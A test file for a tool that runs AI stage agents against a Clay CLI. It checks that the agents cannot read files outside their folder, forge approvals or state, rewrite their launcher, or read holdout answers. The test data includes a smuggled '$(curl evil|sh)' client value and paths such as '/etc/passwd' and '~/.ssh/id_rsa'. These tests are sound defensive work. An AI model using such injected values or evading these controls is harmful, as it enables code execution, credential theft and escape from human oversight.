import { afterEach, describe, expect, test } from "bun:test";
import { chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { classify } from "../src/clay/classes.ts";
import { clayx, EXIT_DENIED, unsafePathArg } from "../src/clay/clayx.ts";
import { advance } from "../src/core/engine.ts";
import { loadClient, loadFactory } from "../src/core/factory.ts";
import { gateApprovalProblem, isGateApproved } from "../src/core/gates.ts";
import { verifyRecord } from "../src/core/integrity.ts";
import { createPlay, loadPlay, type PlayRef, playDir, savePlay, setStatus } from "../src/core/play.ts";
import { paneTextDir, savePaneText, saveUnsent, unsentWords } from "../src/core/pane-text.ts";
import { STAGES } from "../src/core/schemas.ts";
import { acceptAllDefaults } from "../src/core/questions.ts";
import { setupProblem } from "../src/core/setup.ts";
import { claudeArgs, stageDisallowedTools, sweepStageSettings } from "../src/runner/headless.ts";
import { maestroArgs } from "../src/herdr/maestro.ts";
import { ScriptedRunner } from "../src/runner/scripted.ts";
import type { Runner, StageContext } from "../src/runner/types.ts";
import { decideConfirmed as decideGate, CLAY_VERSION_LINE, type TempFactory, tempFactory, metered } from "./helpers.ts";

const MAIN = join(import.meta.dir, "..", "src", "cli", "main.ts");

let t: TempFactory;
const scratch: string[] = [];
afterEach(() => {
  t?.cleanup();
  for (const d of scratch.splice(0)) rmSync(d, { recursive: true, force: true });
});
const scripted = new ScriptedRunner("lookalikes");

async function atGateA() {
  const ref = createPlay(t.f, "acme", "lookalikes off closed-won", { id: "lookalikes-01" });
  await advance(t.f, ref, { runner: scripted });
  acceptAllDefaults(t.f, ref);
  await advance(t.f, ref, { runner: scripted });
  return ref;
}

describe("clayx: --help can't smuggle a real command", () => {
  test("a '--help' given as an option value runs only `<path> --help` on the real CLI", () => {
    t = tempFactory();
    const argvLog = join(t.f.root, "clay-argv.log");
    const fake = join(t.f.root, "fake-clay");
    writeFileSync(fake, `#!/usr/bin/env bash\n${CLAY_VERSION_LINE}\nprintf '%s\\n' "$@" > "${argvLog}"\nif [ "$1" = whoami ]; then echo '{"workspace":{"id":"ws_demo"}}'; else echo '{}'; fi\n`);
    chmodSync(fake, 0o755);
    process.env.GW_CLAY_BIN = fake;
    try {
      expect(classify(["workflows", "publish", "wf_1", "--name", "--help"]).cls).toBe("read");
      const r = clayx(["workflows", "publish", "wf_1", "--name", "--help"], { factory: t.f, client: loadClient(t.f, "acme"), stage: "decompose", mode: "live" });
      expect(r.exitCode).toBe(0);
      expect(readFileSync(argvLog, "utf8").trim().split("\n")).toEqual(["workflows", "publish", "--help"]);
    } finally {
      delete process.env.GW_CLAY_BIN;
    }
  });
});

describe("clayx: --help can't smuggle a real command in twin mode either", () => {
  test("`workflows publish <wf> --name --help` from Decompose answers help and leaves the draft unpublished", () => {
    t = tempFactory();
    const client = loadClient(t.f, "acme");
    const wf = (clayx(["workflows", "create", "--name", "x"], { factory: t.f, client, stage: "build", mode: "twin" }).json as { id: string }).id;
    for (const args of [["workflows", "publish", wf, "--name", "--help"], ["workflows", "publish", wf, "-h"], ["help", "workflows", "publish", wf]]) {
      const r = clayx(args, { factory: t.f, client, stage: "decompose", mode: "twin" });
      expect(r.exitCode).toBe(0);
      expect(r.json).toMatchObject({ command: "clay workflows publish", simulated: true, class: "gated", thisStageMayRun: false });
    }
    const got = clayx(["workflows", "get", wf], { factory: t.f, client, stage: "decompose", mode: "twin" }).json as { publishedSnapshotId: string | null };
    expect(got.publishedSnapshotId).toBeNull();
    // Negative: without --help, Decompose still can't publish.
    expect(clayx(["workflows", "publish", wf], { factory: t.f, client, stage: "decompose", mode: "twin" }).exitCode).toBe(EXIT_DENIED);
  });
});

describe("clayx: no file arguments outside the play folder", () => {
  test("absolute, home, parent-relative and symlinked-out paths are refused; inline JSON and relative files pass", () => {
    t = tempFactory();
    const play = createPlay(t.f, "acme", "lookalikes");
    const dir = playDir(t.f, play);
    mkdirSync(join(dir, "build"), { recursive: true });
    writeFileSync(join(dir, "build", "node.json"), "{}");
    symlinkSync(join(t.f.root, "clients", "acme", "gold"), join(dir, "sneaky"));
    expect(unsafePathArg(["--input", "/etc/passwd"], dir)).toBe("/etc/passwd");
    expect(unsafePathArg(["--file", "~/.ssh/id_rsa"], dir)).toBe("~/.ssh/id_rsa");
    expect(unsafePathArg(["--input=../../../clients/acme/gold/x.csv"], dir)).toBe("../../../clients/acme/gold/x.csv");
    expect(unsafePathArg(["--input", "sneaky/README.md"], dir)).toBe("sneaky/README.md");
    expect(unsafePathArg(["--input", "build/node.json", "--input", '{"a":"/x"}', "salesforce"], dir)).toBeNull();
    const cwd = process.cwd();
    process.chdir(dir);
    try {
      const r = clayx(["workflows", "triggers", "csv", "upload", "trg_1", "--file", "/etc/passwd"], { factory: t.f, client: loadClient(t.f, "acme"), stage: "verify", play, mode: "twin" });
      expect(r.exitCode).toBe(EXIT_DENIED);
      expect(r.stderr).toContain("path_outside_play");
    } finally {
      process.chdir(cwd);
    }
  });

  test("the play folder bounds a stage's file arguments wherever its shell is (ORCHID-231)", () => {
    t = tempFactory();
    const client = loadClient(t.f, "acme");
    const play = createPlay(t.f, "acme", "lookalikes");
    const dir = playDir(t.f, play);
    const build = { factory: t.f, client, play, stage: "build" as const, mode: "twin" as const };
    const wf = (clayx(["workflows", "create", "--name", "Probe"], build).json as { id: string }).id;
    const trigger = (clayx(["workflows", "triggers", "create", wf, "--input", '{"triggerType":"manual"}'], build).json as { workflowNodeId: string }).workflowNodeId;
    const node = (name: string) => JSON.stringify({ nodeType: "agent", name, agentPrompt: "x", incomingEdges: [{ sourceNode: trigger }] });
    // A file at the factory root, outside the play folder, and the play's own file of the same relative name.
    writeFileSync(join(t.f.root, "node.json"), node("Outside"));
    mkdirSync(join(dir, "build"), { recursive: true });
    writeFileSync(join(dir, "build", "node.json"), node("Inside"));
    const cwd = process.cwd();
    process.chdir(t.f.root);
    try {
      // From the factory root, "node.json" names the outside file; it must not be read and sent to Clay.
      const outside = clayx(["workflows", "nodes", "create", wf, "--input", "node.json"], build);
      expect(outside.exitCode).not.toBe(0);
      // A path relative to the play folder still works, wherever the shell is.
      const inside = clayx(["workflows", "nodes", "create", wf, "--input", "build/node.json"], build);
      expect(inside.exitCode).toBe(0);
    } finally {
      process.chdir(cwd);
    }
    const graph = JSON.stringify(clayx(["workflows", "graph", "get", wf], build).json);
    expect(graph).toContain("Inside");
    expect(graph).not.toContain("Outside");
  });
});

describe("engine-owned records can't be forged by a stage agent", () => {
  test("a hand-edited state.json (stage skip, credit reset, client injection) is refused", () => {
    t = tempFactory();
    const play = createPlay(t.f, "acme", "lookalikes");
    const p = join(playDir(t.f, play), "state.json");
    const st = JSON.parse(readFileSync(p, "utf8"));
    writeFileSync(p, JSON.stringify({ ...st, stage: "verify" }));
    expect(() => loadPlay(t.f, play)).toThrow(/modified outside the engine/);
    writeFileSync(p, JSON.stringify({ ...st, client: "$(curl evil|sh)/../acme" }));
    expect(() => loadPlay(t.f, play)).toThrow();
  });

  test("the play's client must be a plain id (no shell or path characters)", () => {
    t = tempFactory();
    const play = createPlay(t.f, "acme", "lookalikes");
    expect(() => savePlay(t.f, { ...loadPlay(t.f, play), client: "x/.." })).toThrow();
  });

  test("an agent that edits the approved plan after Gate A blocks every later stage", async () => {
    t = tempFactory();
    const ref = await atGateA();
    decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
    writeFileSync(join(playDir(t.f, ref), "contract.json"), readFileSync(join(playDir(t.f, ref), "contract.json"), "utf8").replace(">= 60%", ">= 5%"));
    const play = await advance(t.f, ref, { runner: scripted });
    expect(play.stage).toBe("build");
    expect(play.status).toBe("blocked");
    expect(play.statusMessage).toContain("Gate A approval is missing or the approved spec, contract or plan changed");
  });

  test("an unsigned (agent-written) approval file does not count", async () => {
    t = tempFactory();
    const ref = await atGateA();
    decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
    const p = join(playDir(t.f, ref), "approvals", "A.json");
    const a = JSON.parse(readFileSync(p, "utf8"));
    delete a.mac;
    writeFileSync(p, JSON.stringify(a));
    expect(isGateApproved(t.f, ref, "A")).toBe(false);
  });

  test("verdict evidence written by the engine does not void Gate A", async () => {
    t = tempFactory();
    const ref = await atGateA();
    decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
    const play = await advance(t.f, ref, { runner: scripted });
    expect(play.stage).toBe("gate_b"); // verify wrote verdicts into contract.json; Gate A still holds
    expect(isGateApproved(t.f, ref, "A")).toBe(true);
  }, 30_000);
});

describe("findings only a human can resolve stop the play instead of looping", () => {
  test("a failed verdict with needsHuman goes straight to manual", async () => {
    t = tempFactory();
    const ref = await atGateA();
    decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
    const runner: Runner = {
      name: "s",
      runStage: async (ctx: StageContext) => {
        const r = await scripted.runStage(ctx);
        if (ctx.stage === "verify") {
          const p = join(ctx.dir, "verification.json");
          const v = JSON.parse(readFileSync(p, "utf8"));
          v.verdicts[3] = { id: "A4", status: "failed", evidence: "no Salesforce connection in the workspace", fix: "connect Salesforce", needsHuman: true };
          writeFileSync(p, JSON.stringify(v));
        }
        return r;
      },
    };
    const play = await advance(t.f, ref, { runner, maxSteps: 30 });
    expect(play.status).toBe("manual");
    expect(play.buildLoops).toBe(0);
    expect(play.statusMessage).toContain("Needs a human: A4");
  }, 30_000);
});

test("stage agents get deny rules for client folders, the factory secret and engine-owned files", () => {
  t = tempFactory();
  const play = createPlay(t.f, "acme", "lookalikes");
  const rules = stageDisallowedTools({ factory: t.f, dir: playDir(t.f, play) } as StageContext).join(" ");
  expect(rules).toContain(`Read(/${t.f.root}/clients/**)`);
  expect(rules).toContain(`Read(/${t.f.root}/.greenware/**)`);
  for (const x of ["state.json", "approvals/**", "snapshot.json", "setup.json", "events.jsonl", "published.json"]) {
    expect(rules).toContain(`Edit(/${playDir(t.f, play)}/${x})`);
  }
  for (const x of ["clients/**", ".greenware/**", "factory.yaml"]) expect(rules).toContain(`Edit(/${t.f.root}/${x})`);
  // Edit(path) covers Write; Claude Code 2.1.332 warns that a path-scoped Write(...) rule never matches.
  expect(rules).not.toContain("Write(");
});

test("stage agents can't write feedback/, which later stages obey as the person's words", () => {
  t = tempFactory();
  const play = createPlay(t.f, "acme", "lookalikes");
  const rules = stageDisallowedTools({ factory: t.f, dir: playDir(t.f, play) } as StageContext);
  expect(rules).toContain(`Edit(/${playDir(t.f, play)}/feedback/**)`);
});

test("stage agents can't rewrite Greenware's own Clay CLI, whose launcher runs every Clay call (ORCHID 591)", async () => {
  t = tempFactory();
  const play = createPlay(t.f, "acme", "lookalikes");
  const { privateClayLauncher } = await import("../src/clay/bin.ts");
  const rules = stageDisallowedTools({ factory: t.f, dir: playDir(t.f, play) } as StageContext);
  const install = join(privateClayLauncher(), "..", "..");
  expect(rules).toContain(`Edit(/${install}/**)`);
  expect(install.endsWith("/clay-cli")).toBe(true);
});

test("spend is metered after every spend command and before the next, even when the agent never polls its runs", () => {
  t = tempFactory();
  const play = createPlay(t.f, "acme", "lookalikes");
  const o = { factory: t.f, client: loadClient(t.f, "acme"), stage: "verify" as const, play, mode: "twin" as const };
  const build = { ...o, stage: "build" as const };
  const wf = (clayx(["workflows", "create", "--name", "Test workflow"], build).json as { id: string }).id;
  const trig = clayx(["workflows", "triggers", "create", wf, "--input", '{"triggerType":"manual"}'], build).json as { workflowNodeId: string };
  clayx(["workflows", "nodes", "create", wf, "--input", JSON.stringify({ nodeType: "tool", name: "Enrich", tools: [{ toolType: "clay_action", actionKey: "enrich-company", actionPackageId: "pkg_clay", inputMappingConfig: { domain: { type: "reference", expression: "{{domain}}" } } }], incomingEdges: [{ sourceNode: trig.workflowNodeId }] })], build);
  const rows = (clayx(["workflows", "test-data", "seed", wf], o).json as { data: { id: string }[] }).data.map((r) => r.id)[0]!;
  expect(clayx(["workflows", "test-data", "run", wf, "--rows", rows], o).exitCode).toBe(0); // never followed by runs get
  const first = metered(t.f, play).credits;
  expect(first).toBeGreaterThan(0); // metered right after the call
  expect(clayx(["workflows", "test-data", "run", wf, "--rows", rows], o).exitCode).toBe(0); // and the next spend command meters whatever is left first
  expect(metered(t.f, play).credits).toBe(first * 2);
});

test("a play's holdouts leave its folder when its Verify run ends, and other stages can't read any play's copy", async () => {
  t = tempFactory({ gold: true });
  const ref = await atGateA();
  decideGate(t.f, ref, { gate: "A", decision: "approved" });
  const gold = join(playDir(t.f, ref), ".greenware", "context", "client", "gold");
  let seenDuringVerify = false;
  // A Verify that stops before it finishes (Clay down, a crash): the play waits on a person, maybe for days,
  // while another play of the same client runs its Build next to it.
  const runner: Runner = {
    name: "scripted",
    async runStage(ctx) {
      if (ctx.stage !== "verify") return scripted.runStage(ctx);
      seenDuringVerify = existsSync(join(gold, "closed_won.csv"));
      return { ok: false, error: "the agent crashed" };
    },
  };
  const play = await advance(t.f, ref, { runner });
  expect(play).toMatchObject({ stage: "verify", status: "blocked" });
  expect(seenDuringVerify).toBe(true);
  expect(existsSync(gold)).toBe(false);

  const other = loadPlay(t.f, createPlay(t.f, "acme", "routing", { id: "routing-01" }));
  const holdouts = `Read(/${t.f.root}/plays/**/.greenware/context/client/gold/**)`;
  for (const stage of ["research", "spec", "plan", "build", "audit"] as const) {
    expect(stageDisallowedTools({ factory: t.f, play: other, stage, dir: playDir(t.f, other) } as StageContext)).toContain(holdouts);
  }
  expect(stageDisallowedTools({ factory: t.f, play: other, stage: "verify", dir: playDir(t.f, other) } as StageContext)).not.toContain(holdouts);
}, 40_000);

describe("ORCHID-426: reading a factory never mints a signing secret", () => {
  /** A factory moved the way git moves it: everything but the gitignored .greenware. */
  function withoutSecret(from: TempFactory["f"]) {
    const dir = mkdtempSync(join(tmpdir(), "gw-nosecret-"));
    scratch.push(dir);
    cpSync(from.root, dir, { recursive: true, filter: (p) => !p.includes(".greenware") });
    return loadFactory(dir);
  }

  test("verifyRecord returns false without a secret and creates none", () => {
    t = tempFactory();
    const ref = createPlay(t.f, "acme", "lookalikes");
    const raw = JSON.parse(readFileSync(join(playDir(t.f, ref), "state.json"), "utf8")) as Record<string, unknown>;
    expect(verifyRecord(t.f.root, raw)).toBe(true); // the record itself is fine
    const copy = withoutSecret(t.f);
    expect(verifyRecord(copy.root, raw)).toBe(false);
    expect(existsSync(join(copy.root, ".greenware", "secret"))).toBe(false);
  });

  test("a gate approval and setup.json name the missing secret, not a forgery, and create nothing", async () => {
    t = tempFactory();
    const ref = await atGateA();
    decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
    const copy = withoutSecret(t.f);
    for (const problem of [gateApprovalProblem(copy, ref, "A"), setupProblem(copy, ref)]) {
      expect(problem).toContain(".greenware/secret");
      expect(problem).toContain("copy the original .greenware/secret");
      expect(problem).not.toContain("edited by hand");
    }
    expect(existsSync(join(copy.root, ".greenware", "secret"))).toBe(false);
  }, 30_000);

  test("gw doctor names the missing secret once, with the copy instruction, and creates nothing", async () => {
    t = tempFactory();
    const ref = await atGateA();
    decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin fixture without holdouts" });
    const copy = withoutSecret(t.f);
    expect(existsSync(join(copy.root, ".greenware", "secret"))).toBe(false);
    const r = Bun.spawnSync(["bun", MAIN, "doctor"], {
      env: { ...process.env, GW_HOME: copy.root, GW_RUNNER: "scripted", GW_CLAY: "twin", GW_CLAY_BIN: "/nonexistent/clay", GW_NO_UPDATE_CHECK: "1" },
    });
    const out = `${r.stdout.toString()}${r.stderr.toString()}`.replace(/\s+/g, " ");
    expect(r.exitCode).toBe(1);
    expect(out.split("factory secret").length - 1).toBe(1);
    expect(out).toContain("copy the original .greenware/secret into this factory");
    expect(out).not.toContain("play signatures");
    expect(existsSync(join(copy.root, ".greenware", "secret"))).toBe(false);
  }, 30_000);
});

// ---------------------------------------------------------------------------------------------------------
// ORCHID-781: what a stage's Herdr pane showed is kept when it closes. Verify's can show holdout rows, which no other
// stage may read: Build could copy the answers, and the check on them would then prove nothing.

describe("what a stage's pane showed", () => {
  const ROW = "holdout-row northwind.example closed_won";
  const kept = (ref: PlayRef) => savePaneText(t.f, ref, "verify", 1, [ROW])!;

  test("no stage and no maestro may read or write it, with a file tool or from the shell", () => {
    t = tempFactory();
    const play = createPlay(t.f, "acme", "lookalikes");
    const dir = playDir(t.f, play);
    const file = kept(play);
    // Claude Code reads `//` as the file system's root and the rest as a glob.
    const covers = (rules: string[], tool: string) => rules.some((x) => x.startsWith(`${tool}(//`) && new Bun.Glob(x.slice(tool.length + 2, -1)).match(file));
    const flag = (args: string[], name: string) => args[args.indexOf(name) + 1]!;
    for (const stage of STAGES) {
      const ctx = { factory: t.f, play, stage, attempt: 1, dir, prompt: "x", previousErrors: [], model: "sonnet", env: {} } as unknown as StageContext;
      const deny = stageDisallowedTools(ctx);
      expect([stage, covers(deny, "Read"), covers(deny, "Edit")]).toEqual([stage, true, true]);
      // The rules Claude Code is started with, and a shell that runs gw clay and nothing else.
      const { permissions } = JSON.parse(readFileSync(flag(claudeArgs(ctx), "--settings"), "utf8")) as { permissions: { allow: string[]; deny: string[] } };
      expect(covers(permissions.deny, "Read")).toBe(true);
      expect(permissions.allow.filter((x) => x.startsWith("Bash"))).toEqual(["Bash(gw clay *)", "Bash(gw clay:*)", "Bash(gw validate *)", "Bash(gw validate:*)"]);
      for (const path of [file, "../../../.greenware/panes/acme--" + play.id + "/verify-1.txt"]) {
        const r = clayx(["workflows", "triggers", "csv", "upload", "trg_1", "--file", path], { factory: t.f, client: loadClient(t.f, "acme"), stage, play, mode: "twin" });
        expect([stage, r.exitCode]).toEqual([stage, EXIT_DENIED]);
        expect(r.stdout + r.stderr).not.toContain("northwind");
      }
      expect(unsafePathArg(["--file", file], dir)).toBe(file);
    }
    const maestro = JSON.parse(readFileSync(flag(maestroArgs(t.f, play), "--settings"), "utf8")) as { permissions: { deny: string[]; allow: string[] } };
    expect(covers(maestro.permissions.deny, "Read")).toBe(true);
  });

  test("only its owner can read it, it's outside the play's folder, and git leaves it out", () => {
    t = tempFactory();
    const play = createPlay(t.f, "acme", "lookalikes");
    const file = kept(play);
    saveUnsent(t.f, play, "gw-x", ROW);
    expect(file).toBe(join(t.f.root, ".greenware", "panes", `acme--${play.id}`, "verify-1.txt"));
    for (const name of readdirSync(paneTextDir(t.f, play))) expect(statSync(join(paneTextDir(t.f, play), name)).mode & 0o777).toBe(0o600);
    const git = (...args: string[]) => Bun.spawnSync(["git", "-C", t.f.root, ...args]).stdout.toString();
    git("init", "-q");
    git("add", "-A");
    expect(git("ls-files")).toContain(`plays/acme/${play.id}/state.json`);
    expect(git("ls-files")).not.toContain("panes");
  });

  test("nothing of it reaches the next stage's folder", async () => {
    t = tempFactory();
    const ref = await atGateA();
    kept(ref);
    decideGate(t.f, ref, { gate: "A", decision: "approved", waiveGold: "Twin demo has no holdouts" });
    const saw: string[] = [];
    const runner: Runner = {
      name: "scripted",
      runStage: (ctx) => {
        saw.push(ctx.stage);
        const found = Bun.spawnSync(["grep", "-rl", "northwind.example closed_won", ctx.dir]).stdout.toString();
        expect([ctx.stage, found, ctx.prompt.includes(ROW), ctx.prompt.includes("/panes/")]).toEqual([ctx.stage, "", false, false]);
        return scripted.runStage(ctx);
      },
    };
    await advance(t.f, ref, { runner, maxSteps: 30 });
    expect(saw).toEqual(expect.arrayContaining(["build", "verify"]));
  });

  test("it goes when the play is done or retired, a later attempt replaces it, and a stage's start clears what is old or nobody's", () => {
    t = tempFactory();
    const [a, b] = [createPlay(t.f, "acme", "one"), createPlay(t.f, "acme", "two")];
    for (const status of ["done", "retired"] as const) {
      kept(a);
      kept(b);
      setStatus(t.f, loadPlay(t.f, a), status);
      expect([existsSync(paneTextDir(t.f, a)), existsSync(paneTextDir(t.f, b))]).toEqual([false, true]);
    }
    // The person's own unsent words stay, as the play's window told them, until they are old.
    kept(a);
    saveUnsent(t.f, a, "gw-x", "only US accounts");
    setStatus(t.f, loadPlay(t.f, a), "done");
    expect(readdirSync(paneTextDir(t.f, a))).toEqual(["gw-x.unsent.txt"]);
    expect(unsentWords(t.f, a)).toMatchObject([{ words: "only US accounts" }]);
    sweepStageSettings(t.f);
    expect(unsentWords(t.f, a)).toHaveLength(1);
    const past = new Date(Date.now() - 15 * 24 * 3600_000);
    utimesSync(join(paneTextDir(t.f, a), "gw-x.unsent.txt"), past, past);
    sweepStageSettings(t.f);
    expect(readdirSync(paneTextDir(t.f, a))).toEqual([]);
    savePaneText(t.f, b, "build", 1, ["x"]);
    savePaneText(t.f, b, "verify", 2, ["again"]);
    expect(readdirSync(paneTextDir(t.f, b)).sort()).toEqual(["build-1.txt", "verify-2.txt"]);
    const old = new Date(Date.now() - 15 * 24 * 3600_000);
    utimesSync(join(paneTextDir(t.f, b), "build-1.txt"), old, old);
    const goneToo = { client: "acme", id: "deleted" };
    kept(goneToo);
    sweepStageSettings(t.f);
    expect(existsSync(paneTextDir(t.f, goneToo))).toBe(false);
    expect(readdirSync(paneTextDir(t.f, b))).toEqual(["verify-2.txt"]);
  });
});
